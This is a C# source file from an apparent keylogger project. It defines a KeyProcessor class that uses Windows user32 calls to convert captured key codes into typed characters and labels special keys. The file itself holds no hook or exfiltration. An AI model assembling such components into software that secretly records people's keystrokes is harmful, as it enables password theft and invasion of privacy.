using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Windows.Forms;
using KeyLogger.ports;
using System.Runtime.InteropServices;

namespace KeyLogger.adapters;

public class KeyProcessor : IKeyProcessor
{
    [DllImport("user32.dll")]
    static extern int ToUnicodeEx(
    uint wVirtKey,
    uint wScanCode,
    byte[] lpKeyState,
    [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder pwszBuff,
    int cchBuff,
    uint wFlags,
    IntPtr dwhkl);

    [DllImport("user32.dll")]
    static extern bool GetKeyboardState(byte[] lpKeyState);

    [DllImport("user32.dll")]
    static extern IntPtr GetKeyboardLayout(uint idThread);

    [DllImport("user32.dll")]
    static extern uint MapVirtualKey(uint uCode, uint uMapType);

    private string HandleSpecialKeys(Keys key)
    {
        return key switch
        {
            Keys.Space => " ",
            Keys.Enter => "\n",
            Keys.Tab => "[TAB]",
            Keys.Back => "[BACKSPACE]",
            _ => ""
        };
    }

    public string ProcessKey(Keys key)
    {
        byte[] keyboardState = new byte[256];
        GetKeyboardState(keyboardState);

        uint vk = (uint)key;
        uint scanCode = MapVirtualKey(vk, 0);

        StringBuilder buffer = new StringBuilder(5);

        IntPtr layout = GetKeyboardLayout(0);

        int result = ToUnicodeEx(
            vk,
            scanCode,
            keyboardState,
            buffer,
            buffer.Capacity,
            0,
            layout);

        if (result > 0)
        {
            return buffer.ToString();
        }

        return HandleSpecialKeys(key);
    }
}

